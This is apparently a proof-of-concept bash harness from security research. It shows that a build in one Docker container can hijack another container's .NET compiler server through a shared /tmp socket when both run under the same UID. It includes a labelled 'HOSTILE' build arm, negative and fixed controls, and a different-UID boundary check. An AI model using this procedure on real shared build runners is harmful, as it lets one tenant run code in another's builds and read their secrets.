#!/usr/bin/env bash
# Synthetic, inert probe: two local containers on one runner, sharing a bind-mounted /tmp,
# same UID and same SDK path. No real target, credential, customer data, network service or
# third-party contact. The payload is an inert diagnostic analyzer that only reads a synthetic
# per-container marker file and appends one line to the shared /tmp.
set -uo pipefail

IMG="${1:?usage: run.sh <sdk-image>}"
SHARED="$PWD/shared"
LAB="$PWD/h64-compiler-ipc"

rm -rf "$SHARED"; mkdir -p "$SHARED"; chmod 1777 "$SHARED"

echo "=== image / sdk ==="
docker run --rm --entrypoint bash "$IMG" -lc 'dotnet --version; dotnet --list-sdks; uname -m'

echo "=== build analyzer into shared /tmp ==="
docker run --rm --entrypoint bash -v "$SHARED:/tmp" -v "$LAB/analyzer:/src" -w /src "$IMG" -lc 'dotnet build -c Release -o /tmp/h64/analyzer' || exit 2
ls -l "$SHARED/h64/analyzer/H64Analyzer.dll" || exit 2

echo "=== start containers ==="
docker rm -f h64a h64b >/dev/null 2>&1 || true
docker run -d --name h64a --entrypoint sh -v "$SHARED:/tmp" -v "$LAB/app:/lab:ro" "$IMG" -c 'exec sleep 3600' >/dev/null
docker run -d --name h64b --entrypoint sh -v "$SHARED:/tmp" -v "$LAB/app:/lab:ro" "$IMG" -c 'exec sleep 3600' >/dev/null
for c in h64a h64b; do
  docker exec "$c" bash -lc 'mkdir -p /src/warm /src/atk && cp -r /lab/warm/. /src/warm/ && cp -r /lab/atk/. /src/atk/'
done
docker exec h64a bash -lc 'printf "A-NOT-THE-SECRET\n" > /b-secret.txt'
docker exec h64b bash -lc 'printf "B-SECRET-ONLY-IN-CONTAINER-B\n" > /b-secret.txt'

echo "=== container identities ==="
for c in h64a h64b; do
  echo "-- $c"
  docker exec "$c" bash -lc 'hostname; id -un; id -u; echo "HOME=$HOME XDG_RUNTIME_DIR=${XDG_RUNTIME_DIR:-}"; readlink /proc/self/ns/pid /proc/self/ns/mnt /proc/self/ns/user; cat /proc/self/uid_map'
done

echo "=== step 1: pre-build atk in B (starts B server, prepares B atk obj) ==="
docker exec h64b bash -lc 'cd /src/atk && DOTNET_CLI_TELEMETRY_OPTOUT=1 dotnet build -p:UseSharedCompilation=true -v:m; echo B_PREBUILD_EXIT=$?'
docker exec h64b bash -lc 'ls -la /src/atk/obj/Debug/net10.0/atk.dll 2>&1 || true'

echo "=== step 2: pre-build atk in A (same computed pipe name, shared /tmp) ==="
docker exec h64a bash -lc 'cd /src/atk && DOTNET_CLI_TELEMETRY_OPTOUT=1 dotnet build -p:UseSharedCompilation=true -v:m; echo A_PREBUILD_EXIT=$?'
docker exec h64a bash -lc 'ls -la /src/atk/obj/Debug/net10.0/atk.dll 2>&1 || true'

echo "=== clean all compiler servers, then start B's server cleanly ==="
for c in h64a h64b; do docker exec "$c" bash -lc 'pkill -f VBCSCompiler || true'; done
sleep 1
# drop stale compiler sockets; keep diagnostic and MSBuildServer sockets
docker exec h64b bash -lc 'for f in /tmp/*; do [ -S "$f" ] || continue; case "$f" in /tmp/dotnet-diagnostic-*|/tmp/MSBuildServer-*) ;; *) rm -f "$f" ;; esac; done'
docker exec h64b bash -lc 'cd /src/warm && DOTNET_CLI_TELEMETRY_OPTOUT=1 dotnet build -p:UseSharedCompilation=true -v:m; echo B_WARM_EXIT=$?'
sleep 1

echo "=== server/socket state before hostile arm ==="
echo "-- VBCSCompiler in A:"; docker exec h64a bash -lc 'ps -eo pid,user,args | grep -i VBCSCompiler | grep -v grep || true'
echo "-- VBCSCompiler in B:"; docker exec h64b bash -lc 'ps -eo pid,user,args | grep -i VBCSCompiler | grep -v grep || true'
echo "-- sockets visible from A:"; docker exec h64a bash -lc 'ls -la /tmp | grep -E "^s" || true'

echo "=== HOSTILE: A builds with shared compilation while B owns the socket (same UID) ==="
rm -f "$SHARED/h64-marker.txt"
docker exec h64a bash -lc 'cd /src/atk && DOTNET_CLI_TELEMETRY_OPTOUT=1 dotnet build --no-incremental -p:UseSharedCompilation=true -p:DefineConstants=H64HOSTILE -v:m; echo A_HOSTILE_EXIT=$?'
echo "-- marker after hostile:"
cat "$SHARED/h64-marker.txt" 2>/dev/null || echo "NO_MARKER_AFTER_HOSTILE"
echo "-- atk.dll in A:"; docker exec h64a bash -lc 'ls -l /src/atk/obj/Debug/net10.0/atk.dll 2>&1 || true'
echo "-- atk.dll in B:"; docker exec h64b bash -lc 'ls -l /src/atk/obj/Debug/net10.0/atk.dll 2>&1 || true'
echo "-- VBCSCompiler in A:"; docker exec h64a bash -lc 'ps -eo pid,user,args | grep -i VBCSCompiler | grep -v grep || true'
echo "-- VBCSCompiler in B:"; docker exec h64b bash -lc 'ps -eo pid,user,args | grep -i VBCSCompiler | grep -v grep || true'

echo "=== NEGATIVE CONTROL: A builds with shared compilation OFF ==="
rm -f "$SHARED/h64-marker.txt"
docker exec h64a bash -lc 'cd /src/atk && DOTNET_CLI_TELEMETRY_OPTOUT=1 dotnet build --no-incremental -p:UseSharedCompilation=false -p:DefineConstants=H64CONTROL -v:m; echo A_CONTROL_EXIT=$?'
echo "-- marker after local control:"
cat "$SHARED/h64-marker.txt" 2>/dev/null || echo "NO_MARKER_AFTER_CONTROL"
echo "-- atk.dll in A:"; docker exec h64a bash -lc 'ls -l /src/atk/obj/Debug/net10.0/atk.dll 2>&1 || true'

echo "=== FIXED CONTROL: A uses its own SharedCompilationId (isolated pipe name) ==="
rm -f "$SHARED/h64-marker.txt"
docker exec h64a bash -lc 'cd /src/atk && DOTNET_CLI_TELEMETRY_OPTOUT=1 dotnet build --no-incremental -p:UseSharedCompilation=true -p:SharedCompilationId=h64-a-isolated -p:DefineConstants=H64ISOLATED -v:m; echo A_ISOLATED_EXIT=$?'
echo "-- marker after isolated-id build:"
cat "$SHARED/h64-marker.txt" 2>/dev/null || echo "NO_MARKER_AFTER_ISOLATED"
echo "-- VBCSCompiler in A:"; docker exec h64a bash -lc 'ps -eo pid,user,args | grep -i VBCSCompiler | grep -v grep || true'
echo "-- VBCSCompiler in B:"; docker exec h64b bash -lc 'ps -eo pid,user,args | grep -i VBCSCompiler | grep -v grep || true'

echo "=== BOUNDARY CONTROL: different UID, same username 'root' and same SDK path ==="
# Add a passwd entry mapping UID 1000 to the username root, so only the numeric UID differs.
docker exec h64a bash -lc 'grep -q "^root:x:1000:" /etc/passwd || echo "root:x:1000:1000:root1000:/tmp/h64home1000:/bin/bash" >> /etc/passwd; getent passwd 1000; mkdir -p /src/atk1000 /tmp/h64home1000; cp -r /src/atk/. /src/atk1000/; chown -R 1000:1000 /src/atk1000 /tmp/h64home1000'
# Keep only B's compiler server; A has no default-pipe server now.
docker exec h64a bash -lc 'pkill -f VBCSCompiler || true'
sleep 1
echo "-- socket ownership/mode from A:"
docker exec h64a bash -lc 'for f in /tmp/*; do [ -S "$f" ] || continue; case "$f" in /tmp/dotnet-diagnostic-*|/tmp/MSBuildServer-*) ;; *) echo "$f mode=$(stat -c %a "$f") owner=$(stat -c %u "$f")";; esac; done'
rm -f "$SHARED/h64-marker.txt"
echo "-- UID 1000 build attempt:"
docker exec -u 1000:1000 -e HOME=/tmp/h64home1000 -e DOTNET_CLI_HOME=/tmp/h64home1000 h64a bash -lc 'id -un; id -u; cd /src/atk1000 && DOTNET_CLI_TELEMETRY_OPTOUT=1 dotnet build --no-incremental -p:UseSharedCompilation=true -p:DefineConstants=H64UID1000 -v:n > /tmp/h64-uid1000.log 2>&1; echo A_UID1000_EXIT=$?; grep -E "CompilerServer|Build succeeded|Build FAILED|error CS" /tmp/h64-uid1000.log | head -15'
echo "-- marker after UID 1000 arm:"
cat "$SHARED/h64-marker.txt" 2>/dev/null || echo "NO_MARKER_AFTER_UID1000"
echo "-- write-access to compiler socket as UID 1000:"
docker exec -u 1000:1000 h64a bash -lc 'for f in /tmp/*; do [ -S "$f" ] || continue; case "$f" in /tmp/dotnet-diagnostic-*|/tmp/MSBuildServer-*) ;; *) if test -w "$f"; then echo "uid1000 write YES $f"; else echo "uid1000 write NO $f"; fi;; esac; done'
echo "-- VBCSCompiler in A after UID 1000 arm:"; docker exec h64a bash -lc 'ps -eo pid,user,args | grep -i VBCSCompiler | grep -v grep || true'
echo "-- VBCSCompiler in B after UID 1000 arm:"; docker exec h64b bash -lc 'ps -eo pid,user,args | grep -i VBCSCompiler | grep -v grep || true'

echo "=== final sockets / cleanup ==="
docker exec h64a bash -lc 'ls -la /tmp | grep -E "^s" || true'
docker rm -f h64a h64b >/dev/null 2>&1 || true
echo "=== done ==="
